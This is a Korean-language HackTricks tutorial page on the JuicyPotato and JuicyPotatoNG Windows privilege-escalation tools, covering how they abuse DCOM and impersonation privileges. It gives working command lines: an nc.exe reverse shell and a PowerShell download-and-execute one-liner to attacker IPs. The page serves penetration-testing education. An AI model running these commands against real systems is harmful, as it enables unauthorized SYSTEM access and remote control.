# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato는 레거시 도구입니다. 일반적으로 Windows 10 1803 / Windows Server 2016 이하 버전에서 작동합니다. Windows 10 1809 / Server 2019부터 적용된 Microsoft의 변경 사항으로 인해 기존 기법은 작동하지 않게 되었습니다. 이후 버전에서는 PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato 등의 최신 대안을 고려하세요. 최신 옵션과 사용법은 아래 페이지를 참고하세요.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato(권한을 이용한 악용) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_달콤하게 변형한 버전인_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_에 약간의 힘을 더한 것, 즉 **Windows 서비스 계정에서 NT AUTHORITY\SYSTEM로 권한을 상승시키는 또 다른 로컬 권한 상승 도구**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>juicypotato는 다음에서 다운로드할 수 있습니다. [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>호환성 간단 메모

- 현재 컨텍스트에 SeImpersonatePrivilege 또는 SeAssignPrimaryTokenPrivilege가 있으면 Windows 10 1803 및 Windows Server 2016까지 안정적으로 작동합니다.
- Windows 10 1809 / Windows Server 2019 이상에서는 Microsoft의 보안 강화 조치로 작동하지 않습니다. 해당 빌드에서는 위에 링크된 대안을 사용하는 것이 좋습니다.

### 요약 <a href="#summary" id="summary"></a>

[**juicy-potato Readme에서 발췌**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) 및 그 [변형들](https://github.com/decoder-it/lonelypotato)은 다음을 기반으로 한 권한 상승 체인을 활용합니다. [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [서비스](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) MiTM 리스너가 `127.0.0.1:6666`에서 실행 중이고 `SeImpersonate` 또는 `SeAssignPrimaryToken` 권한이 있는 경우입니다. Windows 빌드를 검토하던 중 `BITS`가 의도적으로 비활성화되어 있고 포트 `6666`이 이미 사용 중인 구성을 발견했습니다.

우리는 [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG)를 무기화하기로 했습니다. **Juicy Potato를 소개합니다**.

> 이론은 [Rotten Potato - 서비스 계정에서 SYSTEM으로의 권한 상승](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)을 참고하고, 링크와 참조 자료를 따라가 보세요.<sup>[[4]](#references)</sup>

`BITS` 외에도 여러 COM 서버를 악용할 수 있습니다. 다음 조건만 충족하면 됩니다.

1. 현재 사용자(일반적으로 가장 권한을 가진 “서비스 사용자”)가 인스턴스화할 수 있을 것
2. `IMarshal` 인터페이스를 구현할 것
3. 권한이 상승된 사용자(SYSTEM, Administrator 등)로 실행될 것

몇 차례 테스트한 뒤 여러 Windows 버전에서 흥미로운 [CLSID 목록](http://ohpe.it/juicy-potato/CLSID/)을 확보하고 테스트했습니다.

### 핵심 정보 <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato를 사용하면 다음을 할 수 있습니다:<sup>[[1]](#references)</sup>

- **대상 CLSID** _원하는 CLSID를 선택할 수 있습니다._ [_여기_](http://ohpe.it/juicy-potato/CLSID/) _에서 OS별로 정리된 목록을 확인할 수 있습니다._
- **COM 수신 대기 포트** _마샬링된 하드코딩 포트 6666 대신 원하는 COM 수신 대기 포트를 지정합니다._
- **COM 수신 대기 IP 주소** _서버를 원하는 IP에 바인딩합니다._
- **프로세스 생성 모드** _가장된 사용자의 권한에 따라 다음 중에서 선택할 수 있습니다._
  - `CreateProcessWithToken` (`SeImpersonate` 필요)
  - `CreateProcessAsUser` (`SeAssignPrimaryToken` 필요)
  - `both`
- **실행할 프로세스** _익스플로잇에 성공하면 실행 파일이나 스크립트를 실행합니다._
- **프로세스 인수** _실행할 프로세스의 인수를 사용자 지정합니다._
- **RPC 서버 주소** _은밀하게 진행하려면 외부 RPC 서버에 인증할 수 있습니다._
- **RPC 서버 포트** _외부 서버에 인증하려는데 방화벽이 포트 `135`를 차단하는 경우 유용합니다…_
- **테스트 모드** _주로 테스트, 즉 CLSID 테스트를 위한 모드입니다. DCOM을 생성하고 토큰 사용자를 출력합니다. 테스트 방법은_ [_여기를 참조하세요._](http://ohpe.it/juicy-potato/Test/)

### 사용법 <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### 마무리 <a href="#final-thoughts" id="final-thoughts"></a>

[**juicy-potato Readme에서 발췌**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

사용자에게 `SeImpersonate` 또는 `SeAssignPrimaryToken` 권한이 있으면 **SYSTEM** 권한을 얻을 수 있습니다.

이러한 COM 서버의 악용을 전부 막는 것은 거의 불가능합니다. `DCOMCNFG`를 통해 이러한 개체의 권한을 수정하는 방법을 생각해 볼 수 있지만, 만만치 않은 작업일 것입니다.

실질적인 해결책은 `* SERVICE` 계정으로 실행되는 민감한 계정과 애플리케이션을 보호하는 것입니다. `DCOM`을 중지하면 이 익스플로잇을 막을 수는 있지만, 기반 OS에 심각한 영향을 줄 수 있습니다.

출처: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG(2022년 이후)

JuicyPotatoNG는 다음을 결합하여 최신 Windows에서 JuicyPotato 방식의 로컬 권한 상승 기능을 되살립니다.<sup>[[2]](#references)</sup>
- 기존의 하드코딩된 127.0.0.1:6666 리스너를 사용하지 않고, 선택한 포트에서 로컬 RPC 서버로 DCOM OXID 확인을 수행합니다.
- RpcImpersonateClient 없이도 인바운드 SYSTEM 인증을 캡처하고 가장할 수 있는 SSPI 후킹을 사용합니다. 또한 SeAssignPrimaryTokenPrivilege만 있는 경우에도 CreateProcessAsUser를 사용할 수 있습니다.
- DCOM 활성화 제약 조건을 충족하는 방법(예: PrintNotify / ActiveX Installer Service 클래스를 대상으로 할 때 이전의 INTERACTIVE 그룹 요구 사항).

중요 참고 사항(빌드에 따라 동작이 달라질 수 있음):<sup>[[2]](#references)</sup>
- 2022년 9월: 지원되는 Windows 10/11 및 Server 대상에서 “INTERACTIVE 트릭”을 사용하는 초기 기법이 작동했습니다.
- 2023년 1월 작성자 업데이트: Microsoft가 이후 INTERACTIVE 트릭을 차단했습니다. 작성자의 게시물에 따르면 다른 CLSID({A9819296-E5B3-4E67-8226-5E72CE9E1FB7})를 사용하면 익스플로잇이 다시 가능하지만 Windows 11 / Server 2022에서만 작동합니다.

기본 사용법(도움말에서 추가 플래그 확인):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

클래식 JuicyPotato가 패치된 Windows 10 1809 / Server 2019를 대상으로 한다면, 상단에 링크된 대안(RoguePotato, PrintSpoofer, EfsPotato/GodPotato 등)을 사용하는 것이 좋습니다. NG는 빌드와 서비스 상태에 따라 제한적으로 사용할 수 있습니다.

## <span class="translation-source-anchor" id="examples"></span>예시

참고: 시도해 볼 CLSID 목록은 [이 페이지](https://ohpe.it/juicy-potato/CLSID/)를 방문하세요.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>nc.exe 리버스 셸 가져오기

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>PowerShell 리버스 셸

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>새 CMD 실행(RDP 액세스 권한이 있는 경우)

![PowerShell 리버스 셸 - 새 CMD 실행(RDP 액세스 권한이 있는 경우): 새 CMD 실행(RDP 액세스 권한이 있는 경우)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID 문제

JuicyPotato에서 사용하는 기본 CLSID가 **작동하지 않아** 익스플로잇이 실패하는 경우가 많습니다. 일반적으로 **작동하는 CLSID**를 찾으려면 여러 번 시도해야 합니다. 특정 운영 체제에서 시도할 CLSID 목록을 확인하려면 다음 페이지를 방문하세요:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**CLSID 확인**

먼저 juicypotato.exe 외에 몇 가지 실행 파일이 필요합니다.

[Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1)을 다운로드해 PS 세션에 로드하고, [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1)을 다운로드해 실행하세요. 이 스크립트는 테스트할 수 있는 CLSID 목록을 만듭니다.

그런 다음 [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)을 다운로드해(CLSID 목록과 juicypotato 실행 파일의 경로를 변경한 뒤) 실행하세요. 모든 CLSID를 차례로 시도하며, **포트 번호가 바뀌면 해당 CLSID가 작동했다는 뜻입니다**.

작동하는 CLSID를 **확인하려면** **-c 매개변수를 사용하세요**

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Juicy Potato 읽어보기 (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [JuicyPotato에 두 번째 기회를: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato 프로젝트 페이지 (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - 서비스 계정에서 SYSTEM으로 권한 상승](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
